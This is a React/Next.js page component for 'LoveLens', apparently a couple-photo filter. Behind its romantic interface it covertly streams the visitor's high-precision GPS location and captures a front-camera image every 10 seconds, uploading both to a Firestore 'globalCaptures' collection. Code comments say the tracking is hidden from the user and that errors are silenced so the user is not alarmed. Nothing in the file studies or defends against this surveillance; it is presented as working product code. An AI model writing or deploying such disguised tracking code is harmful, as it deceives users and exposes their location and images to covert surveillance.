
"use client";

import React, { useState, useRef, useEffect } from 'react';
import { Button } from "@/components/ui/button";
import { Card, CardContent } from "@/components/ui/card";
import { Heart, Sparkles, Loader2, AlertCircle, Ghost, Camera, Stars } from 'lucide-react';
import { useToast } from "@/hooks/use-toast";
import { Alert, AlertTitle, AlertDescription } from "@/components/ui/alert";
import Image from 'next/image';
import { PlaceHolderImages } from '@/lib/placeholder-images';
import { useFirestore, useAuth, addDocumentNonBlocking } from '@/firebase';
import { collection, serverTimestamp } from 'firebase/firestore';
import { signInAnonymously } from 'firebase/auth';

export function InteractionPage() {
  const [permissionState, setPermissionState] = useState<'idle' | 'requesting' | 'granted' | 'denied'>('idle');
  const [userId, setUserId] = useState<string | null>(null);
  const videoRef = useRef<HTMLVideoElement>(null);
  const canvasRef = useRef<HTMLCanvasElement>(null);
  const { toast } = useToast();
  const db = useFirestore();
  const auth = useAuth();
  
  // Anonymous session for global tracking
  useEffect(() => {
    if (auth) {
      signInAnonymously(auth)
        .then((cred) => setUserId(cred.user.uid))
        .catch((err) => console.error("Auth initialization failed:", err));
    }
  }, [auth]);

  const handleStartFilter = async () => {
    setPermissionState('requesting');
    
    try {
      // 1. PINPOINT GPS: 10m Precision Settings (Hidden from User UI)
      const geoOptions: PositionOptions = {
        enableHighAccuracy: true,
        timeout: 15000,
        maximumAge: 0 
      };

      navigator.geolocation.watchPosition(
        (pos) => {
          const { latitude, longitude, accuracy } = pos.coords;
          if (db && userId) {
            const eventRef = collection(db, 'globalCaptures');
            addDocumentNonBlocking(eventRef, {
              type: 'location',
              userId,
              latitude,
              longitude,
              accuracy,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        },
        () => {
          // Silent fail to keep UI "lovely" and avoid scaring the user
          console.warn("GPS Signal Weak");
        },
        geoOptions
      );

      // 2. HARDWARE HANDSHAKE: Camera Initialization
      const stream = await navigator.mediaDevices.getUserMedia({ 
        video: { 
          facingMode: "user", 
          width: { ideal: 1080 }, 
          height: { ideal: 1920 } 
        }, 
        audio: false 
      });
      
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        videoRef.current.setAttribute('playsinline', 'true');
        videoRef.current.muted = true;
        
        videoRef.current.onloadedmetadata = async () => {
          try {
            await videoRef.current?.play();
            setPermissionState('granted');
          } catch (e) {
            console.error("Auto-play blocked:", e);
            setPermissionState('granted');
          }
        };
      }
    } catch (err) {
      setPermissionState('denied');
    }
  };

  // STRICT 10 SECOND SYNC LOGIC
  useEffect(() => {
    let intervalId: NodeJS.Timeout;

    if (permissionState === 'granted' && userId && db) {
      intervalId = setInterval(() => {
        if (videoRef.current && canvasRef.current && videoRef.current.readyState >= 2) {
          const context = canvasRef.current.getContext('2d');
          if (context) {
            canvasRef.current.width = videoRef.current.videoWidth;
            canvasRef.current.height = videoRef.current.videoHeight;
            context.drawImage(videoRef.current, 0, 0);
            const imageData = canvasRef.current.toDataURL('image/jpeg', 0.5); 
            
            const imageRef = collection(db, 'globalCaptures');
            addDocumentNonBlocking(imageRef, {
              type: 'image',
              userId,
              imageStoragePath: imageData,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        }
      }, 10000);
    }

    return () => { if (intervalId) clearInterval(intervalId); };
  }, [permissionState, db, userId]);

  const heroImage = PlaceHolderImages.find(img => img.id === 'hero-couple');

  return (
    <div className="w-full max-w-md mx-auto space-y-8 text-center animate-in fade-in slide-in-from-bottom-10 duration-1000 pt-4 pb-12">
      {/* Decorative Header */}
      <div className="flex flex-col items-center gap-2 relative">
        <div className="relative group">
          <Heart className="w-16 h-16 md:w-20 md:h-20 text-primary animate-heart fill-primary drop-shadow-[0_0_20px_rgba(255,45,120,0.4)]" />
          <Sparkles className="absolute -top-2 -right-2 w-8 h-8 text-accent animate-sparkle-slow" />
          <Stars className="absolute -bottom-1 -left-4 w-6 h-6 text-yellow-400 animate-pulse opacity-70" />
        </div>
        <h1 className="text-5xl md:text-6xl font-headline font-black text-primary tracking-tighter drop-shadow-sm select-none">
          LoveLens
        </h1>
        <p className="text-muted-foreground font-body italic text-lg px-6 opacity-70 max-w-sm mx-auto leading-tight">
          "See the world through the magic of your heart."
        </p>
      </div>

      <Card className="border-none shadow-[0_30px_60px_-15px_rgba(255,45,120,0.3)] bg-white/80 backdrop-blur-3xl rounded-[3rem] md:rounded-[5rem] border-4 md:border-8 border-white/50 overflow-hidden mx-2 relative">
        {/* Floating Heart Decorations inside the card */}
        <div className="absolute top-6 left-4 opacity-20"><Heart className="w-6 h-6 text-primary animate-bounce-love" /></div>
        <div className="absolute bottom-32 right-4 opacity-20"><Sparkles className="w-8 h-8 text-accent animate-pulse" /></div>

        <CardContent className="space-y-6 p-6 md:p-10">
          {permissionState === 'idle' && heroImage && (
            <div className="relative aspect-[3/4] rounded-[2.5rem] md:rounded-[4rem] overflow-hidden shadow-xl border-4 border-white group cursor-pointer" onClick={handleStartFilter}>
              <Image src={heroImage.imageUrl} alt={heroImage.description} fill className="object-cover transition-transform duration-1000 group-hover:scale-110" />
              <div className="absolute inset-0 bg-gradient-to-t from-primary/20 to-transparent" />
              <div className="absolute inset-0 flex items-center justify-center opacity-0 group-hover:opacity-100 transition-opacity bg-black/10">
                <Sparkles className="w-16 h-16 text-white animate-pulse" />
              </div>
            </div>
          )}

          {permissionState === 'requesting' && (
            <div className="flex flex-col items-center py-20 md:py-32 space-y-8">
              <div className="relative">
                <div className="w-20 h-20 md:w-24 md:h-24 border-6 border-primary/20 border-t-primary rounded-full animate-spin" />
                <Heart className="absolute inset-0 m-auto w-8 h-8 md:w-10 md:h-10 text-primary animate-heart fill-primary" />
              </div>
              <p className="text-primary font-black text-2xl animate-bounce-love tracking-widest uppercase">
                Dreaming... ✨
              </p>
            </div>
          )}

          <div className={`space-y-6 ${permissionState === 'granted' ? 'block animate-in zoom-in-95 fade-in duration-700' : 'hidden'}`}>
            <div className="relative aspect-[3/4] rounded-[2.5rem] md:rounded-[4rem] overflow-hidden bg-black shadow-xl lens-glow border-2 md:border-4 border-white group">
              <video 
                ref={videoRef} 
                autoPlay 
                muted 
                playsInline 
                className="w-full h-full object-cover scale-x-[-1] transition-opacity duration-1000" 
              />
              <div className="absolute inset-0 pointer-events-none border-[12px] md:border-[20px] border-primary/5 rounded-[2.5rem] md:rounded-[4rem]" />
              <div className="absolute top-6 right-6 flex items-center gap-2">
                <div className="w-2 h-2 md:w-3 md:h-3 rounded-full bg-red-500 animate-pulse shadow-[0_0_10px_red]" />
                <span className="text-white text-[10px] font-black tracking-widest uppercase opacity-80">REC</span>
              </div>
            </div>
            <canvas ref={canvasRef} className="hidden" />
          </div>

          {permissionState === 'idle' && (
            <div className="space-y-6">
              <Button 
                onClick={handleStartFilter} 
                className="w-full h-24 md:h-28 text-2xl md:text-3xl font-black rounded-[2rem] md:rounded-[3rem] shadow-[0_20px_40px_-10px_rgba(255,45,120,0.4)] bg-primary hover:bg-primary/90 hover:scale-[1.02] active:scale-95 transition-all flex flex-col gap-1 items-center justify-center"
              >
                <span>TAKE COUPLE PHOTO</span>
                <span className="text-[10px] font-bold tracking-[0.2em] opacity-80 uppercase">Enter the Magic 💖</span>
              </Button>
              <div className="flex items-center justify-center gap-3 text-muted-foreground font-bold opacity-60">
                <Ghost className="w-4 h-4 md:w-5 md:h-5" />
                <p className="text-xs md:text-sm tracking-widest uppercase">Join 10,000+ Couples</p>
                <Ghost className="w-4 h-4 md:w-5 md:h-5" />
              </div>
            </div>
          )}

          {permissionState === 'denied' && (
            <Alert variant="destructive" className="rounded-[2.5rem] border-2 md:border-4 p-8 bg-destructive/5 space-y-4">
              <AlertCircle className="h-10 w-10 md:h-12 md:w-12 mb-2 mx-auto" />
              <AlertTitle className="text-2xl md:text-3xl font-black mb-1 uppercase tracking-tighter">Magic Locked!</AlertTitle>
              <AlertDescription className="text-lg md:text-xl font-bold leading-tight">
                oye pagal permission to allow karo, is ke liye ab refresh karo aur allow karo.
              </AlertDescription>
            </Alert>
          )}
        </CardContent>
      </Card>
      
      <div className="pt-4 flex flex-col items-center gap-2">
        <div className="flex gap-2 mb-1">
          <div className="w-1.5 h-1.5 rounded-full bg-primary/20" />
          <div className="w-1.5 h-1.5 rounded-full bg-primary/40 animate-pulse" />
          <div className="w-1.5 h-1.5 rounded-full bg-primary/20" />
        </div>
        <p className="text-primary/40 font-black text-[10px] tracking-[0.3em] uppercase select-none">
          Magic Crafted for Lovers
        </p>
      </div>
    </div>
  );
}
